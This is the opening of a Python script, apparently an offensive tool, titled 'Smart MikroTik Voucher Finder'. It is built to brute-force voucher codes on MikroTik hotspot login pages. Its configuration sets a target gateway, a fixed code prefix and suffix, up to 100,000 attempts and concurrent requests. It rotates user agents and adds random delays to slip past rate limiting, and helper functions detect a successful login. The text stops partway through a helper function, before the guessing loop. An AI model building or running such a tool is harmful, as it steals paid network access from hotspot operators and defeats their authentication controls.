#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║  Smart MikroTik Voucher Finder — V15                          ║
║  • English Interface                                          ║
║  • HOK Skull Banner                                           ║
║  • Auto gateway detection (ip route + /proc/net/route)        ║
║  • Hotspot page discovery + redirect handling                 ║
║  • Network monitoring / change / disconnect alerts            ║
║  • User session + Cookies monitoring                          ║
║  • Last 5 verified vouchers (SQLite)                          ║
║  • Response time + adaptive delay + Semaphore                 ║
║  • uptime-reset success detection (V14 core preserved)        ║
╚══════════════════════════════════════════════════════════════╝
"""

import os, re, sys, json, time, random, asyncio, sqlite3, contextlib
import socket, struct, subprocess
from urllib.parse import urljoin, urlparse
from datetime import datetime


def _install(pkg):
    try:
        __import__(pkg)
    except ImportError:
        print(f"[*] Installing: {pkg} ...")
        os.system(f"{sys.executable} -m pip install {pkg}")


for _p in ("aiohttp", "bs4", "colorama"):
    _install(_p)

import aiohttp
from bs4 import BeautifulSoup
from colorama import Fore, Style, init
init(autoreset=True)


# ==================== CONFIG ====================
STATUS_PATH          = "/status?var=callBack"
DEFAULT_TARGET       = "http://7.7.7.7"
DEFAULT_PREFIX       = "530495"
DEFAULT_SUFFIX       = "32"
DEFAULT_VAR_DIGITS   = 1
DEFAULT_MAX_ATTEMPTS = 100000

MAX_CONCURRENT     = 15
REQUEST_TIMEOUT    = 7
STATUS_TIMEOUT     = 3
RETRY_ATTEMPTS     = 2
RETRY_DELAY        = 0.8
DELAY_MIN          = 0.5
DELAY_MAX          = 1.2
BATCH_SIZE         = 50
BATCH_REST         = 5
RAPID_CHECKS       = [0.0, 0.05, 0.1, 0.2, 0.35, 0.6, 1.0, 1.5, 2.2]
FRESH_UPTIME_SECONDS = 15
DEBUG_FIRST_N      = 2

NET_CHECK_INTERVAL = 20
CONNECTIVITY_URLS  = [
    "http://connectivitycheck.gstatic.com/generate_204",
    "http://captive.apple.com/hotspot-detect.html",
]
SLOW_RESPONSE_MS   = 2000
VERY_SLOW_MS       = 5000

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
]


# ==================== HELPERS ====================
def is_logged_in(value):
    if isinstance(value, bool):
        return value
    return str(value).strip().lower() in ("yes", "true", "1", "on")


def status_is_active(st):
    if not st or not isinstance(st, dict):
        return False
    if not is_logged_in(st.get("logged_in")):
        return False
    ip = str(st.get("ip", "")).strip()
    uptime = str(st.get("uptime", "")).strip()
    user = get_status_username(st) or ""
    if user and user not in ("-", "N/A"):
        return True
    if ip and ip != "-" and uptime and uptime not in ("-", ""):
        return True
    return False


def get_status_username(st):
    if not st or not isinstance(st, dict):
        return None
    for key in ("username", "Username", "name", "Name", "user", "login",
                "user_name", "user-name", "usr"):
        v = st.get(key)
        if v is not None:
            v = str(v).strip()
            if v and v not in ("-", "N/A", "---", ""):
                return v
    return None


def parse_uptime_seconds(s):
    if not s:
        return -1
    m = re.match(r'(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$', str(s).strip())
    if not m:
        return -1
    d = int(m.group(1) or 0)
    h = int(m.group(2) or 0)
    mi = int(m.group(3) or 0)
    sec = int(m.group(4) or 0)
    return d * 86400 + h * 3600 + mi * 60 + sec


def human_bytes(n):
    try:
        v = float(n)
    except (TypeError, ValueError):
        return "0 B"
    units = ["B", "KB", "MB", "GB", "TB"]
    i = 0
    while v >= 1024 and i < len(units) - 1:
        v /= 1024.0
        i += 1
    return f"{v:.2f} {units[i]}"


def safe_json(text):
    if not text:
        return None
    try:
        return json.loads(text)
    except Exception:
        pass
    s, e = text.find("{"), text.rfind("}")
    if s != -1 and e > s:
        try:
            return json.loads(text[s:e + 1])
        except Exception:
            return None
    return None


def clean_url(raw):
    raw = raw.strip()
    if not raw:
        return DEFAULT_TARGET
    if not raw.lower().startswith(("http://", "https://")):
        raw = "http://" + raw
    raw = re.sub(r"/ilogin", "/login", raw, flags=re.IGNORECASE)
    raw = raw.split("#")[0].split("?")[0]
    return raw


def sanitize_name(name):
    name = name.strip()
    if not name:
        return ""
    name = re.s
